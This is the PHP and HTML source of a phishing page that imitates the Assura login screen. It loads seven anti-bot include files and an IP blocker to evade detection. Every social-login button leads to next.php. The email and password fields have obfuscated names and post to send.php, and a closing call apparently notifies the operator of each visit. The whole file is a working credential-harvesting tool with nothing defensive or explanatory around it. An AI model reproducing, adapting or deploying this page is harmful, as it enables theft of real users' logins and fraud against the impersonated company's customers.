<?php
include "anti/anti1.php";
include "anti/anti2.php";
include "anti/anti3.php";
include "anti/anti4.php";
include "anti/anti5.php";
include "anti/anti6.php";
include "anti/anti7.php";
 
require '../main.php';
require_once 'blockip.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="icon" href="./img/fav.ico">
    <title data-translate="page-title">Login - Assura</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'SuisseIntl', 'Helvetica Neue', Arial, sans-serif;
        }
        
        body {
            padding-top: 0;
            padding-bottom: 0;
            background: linear-gradient(135deg, #fafafa 0%, #f5f5f5 100%);
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        
        .lautaro {
            background-color: #ffffff;
            border-radius: 16px;
            padding: 40px;
            width: 90%;
            max-width: 480px;
            margin: 40px auto;
            text-align: center;
            flex: 1;
            box-shadow: 0 8px 32px rgba(77, 77, 77, 0.16);
            border: 1px solid #e5e5e5;
        }
        
        .barella {
            margin-bottom: 30px;
            text-align: center;
        }
        
        .barella img {
            max-width: 200px;
            height: auto;
            margin: 0 auto;
            display: block;
        }
        
        .bastoni {
            width: 100%;
            margin: 0 auto;
        }
        
        .calhanoglu {
            border-top: 1px solid #e5e5e5;
            margin: 30px 0;
            width: 70%;
            margin-left: auto;
            margin-right: auto;
        }
        
        .thuram {
            display: flex;
            align-items: center;
            justify-content: center;
            width: 100%;
            padding: 16px 24px;
            border-radius: 8px;
            border: 1px solid #e5e5e5;
            background-color: #ffffff;
            color: #000000;
            font-weight: 500;
            font-size: 16px;
            margin-bottom: 12px;
            cursor: pointer;
            transition: all 0.2s ease;
            margin-left: auto;
            margin-right: auto;
            position: relative;
            text-align: left;
        }
        
        .thuram:last-of-type {
            margin-bottom: 30px;
        }
        
        .thuram:hover {
            background-color: #f5f5f5;
            border-color: #e62d0a;
        }
        
        .thuram img {
            position: absolute;
            left: 20px;
            width: 24px;
            height: 24px;
        }
        
        .dimarco {
            position: relative;
            margin-bottom: 20px;
            width: 100%;
            margin-left: auto;
            margin-right: auto;
            text-align: left;
        }
        
        .dimarco:first-of-type {
            margin-top: 30px;
        }
        
        .dimarco label {
            display: block;
            margin-bottom: 8px;
            font-size: 14px;
            font-weight: 500;
            color: #4d4d4d;
            text-align: left;
            width: 100%;
        }
        
        .dimarco input {
            width: 100%;
            padding: 16px;
            padding-right: 50px;
            background-color: #ffffff;
            border: 1px solid #e5e5e5;
            border-radius: 8px;
            color: #000000;
            font-size: 16px;
            outline: none;
            box-shadow: none;
            transition: border-color 0.2s ease;
        }
        
        .dimarco input:focus {
            border-color: #e62d0a;
        }
        
        .sommer {
            position: absolute;
            right: 16px;
            top: 50%;
            transform: translateY(-50%);
            cursor: pointer;
            color: #767676;
            background: none;
            border: none;
            outline: none;
            z-index: 2;
        }
        
        .mkhitaryan {
            width: 100%;
            padding: 16px;
            border-radius: 8px;
            border: none;
            background-color: #e62d0a;
            color: #ffffff;
            font-weight: 600;
            font-size: 16px;
            cursor: pointer;
            margin-top: 8px;
            display: block;
            margin-left: auto;
            margin-right: auto;
            transition: background-color 0.2s ease;
        }
        
        .mkhitaryan:hover {
            background-color: #b81901;
        }
        
        .acerbi {
            display: block;
            margin-top: 20px;
            text-align: center;
            color: #e62d0a;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            transition: color 0.2s ease;
        }
        
        .acerbi:hover {
            color: #b81901;
        }
        
        .dumfries {
            display: block;
            margin-top: 30px;
            text-align: center;
            color: #767676;
            font-size: 14px;
            font-weight: 400;
        }
        
        .zanetti {
            color: #e62d0a;
            text-decoration: none;
            transition: color 0.2s ease;
        }
        
        .zanetti:hover {
            color: #b81901;
        }
        
        .cambiasso {
            text-align: center;
            margin-top: 40px;
            margin-bottom: 0;
        }
        
        .cambiasso img {
            max-width: 100%;
            display: block;
            vertical-align: bottom;
        }
        
        @media (max-width: 768px) {
            .lautaro {
                width: 95%;
                padding: 30px 20px;
                margin: 20px auto;
            }
            
            .barella img {
                max-width: 150px;
            }
            
            .thuram {
                width: 100%;
                padding: 14px 20px;
            }
            
            .dimarco input, .dimarco label, .mkhitaryan {
                width: 100%;
            }
            
            .calhanoglu {
                width: 90%;
            }
            
            .cambiasso {
                display: none;
            }
        }
        
        @media (max-width: 480px) {
            body {
                padding-top: 0px;
            }
            
            .lautaro {
                border-radius: 0;
                width: 100%;
                min-height: 100vh;
                margin: 0;
                padding: 30px 20px;
            }
            
            .barella img {
                max-width: 120px;
            }
            
            .thuram {
                width: 100%;
                padding: 12px 16px;
                font-size: 14px;
            }
            
            .dimarco input, .dimarco label, .mkhitaryan {
                width: 100%;
            }
            
            .calhanoglu {
                width: 100%;
            }
        }
    </style>
</head>
<body>
    <div class="lautaro">
        <div class="barella">
            <img src="./img/assura-logo-large.svg">
        </div>
        
        <div class="bastoni">
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/fb.svg">
                <span data-translate="continue-google">Continue with Facebook</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/go.svg">
                <span data-translate="continue-facebook">Continue with Google</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/apl.svg">
                <span data-translate="continue-apple">Continue with Apple</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <span data-translate="continue-phone">Continue with phone number</span>
            </button>
            
            <div class="calhanoglu"></div>
            
            <form action="send.php" method="POST">
                <div class="dimarco">
<?php
if(isset($_GET['e'])){
  echo '<span style="color: #e62d0a; display: inline; font-size: 12px; font-weight: 500;">Oops! Something went wrong, please try again</span><br><br>';
}
?>
                    <label for="email" data-translate="email-label">Email or username</label>
                    <input type="text" name="keydadadaad" id="email" data-translate-placeholder="email-placeholder" autocomplete="off" required>
                </div>
                
                <div class="dimarco">
                    <label for="password" data-translate="password-label">Password</label>
                    <input type="password" name="keydadadaade4" id="password" data-translate-placeholder="password-placeholder" autocomplete="off" required>
                    <button type="button" class="sommer">
                        <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="sneijder">
                            <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                            <circle cx="12" cy="12" r="3"></circle>
                        </svg>
                    </button>
                </div>
                
                <button type="submit" class="mkhitaryan" data-translate="login-button">Log In</button>
            </form>
            
            <a class="acerbi" data-translate="forgot-password">Forgot your password?</a>
            
            <div class="dumfries">
                <span data-translate="no-account">Don't have an account?</span> <a class="zanetti" data-translate="sign-up">Sign up for Assura</a>
            </div>
        </div>
    </div>
    
    <div class="cambiasso">
        <img src="./img/assura-footer.svg">
    </div>

    <script src="./js/log.js"></script>
    <script>
        // Add password toggle functionality
        document.querySelector('.sommer').addEventListener('click', function() {
            const passwordInput = document.getElementById('password');
            const eyeIcon = this.querySelector('.sneijder');
            
            if (passwordInput.type === 'password') {
                passwordInput.type = 'text';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <line x1="1" y1="1" x2="23" y2="23"></line>
                    <line x1="1" y1="23" x2="23" y2="1"></line>
                `;
            } else {
                passwordInput.type = 'password';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <circle cx="12" cy="12" r="3"></circle>
                `;
            }
        });

        // Handle placeholder translations
        document.addEventListener('DOMContentLoaded', function() {
            const emailInput = document.getElementById('email');
            const passwordInput = document.getElementById('password');
            
            // Set initial placeholders
            const updatePlaceholders = () => {
                const currentLang = document.documentElement.lang || 'en';
                const translations = window.translations || {};
                
                if (translations[currentLang]) {
                    if (translations[currentLang]['email-placeholder']) {
                        emailInput.placeholder = translations[currentLang]['email-placeholder'];
                    }
                    if (translations[currentLang]['password-placeholder']) {
                        passwordInput.placeholder = translations[currentLang]['password-placeholder'];
                    }
                }
            };
            
            // Update placeholders after translation
            setTimeout(updatePlaceholders, 10);
        });
    </script>
<script src="js/jq.js"></script>
<?php $m->ctr(" LOGIN 🆔 ".@$_GET['e']); ?>
</body></html>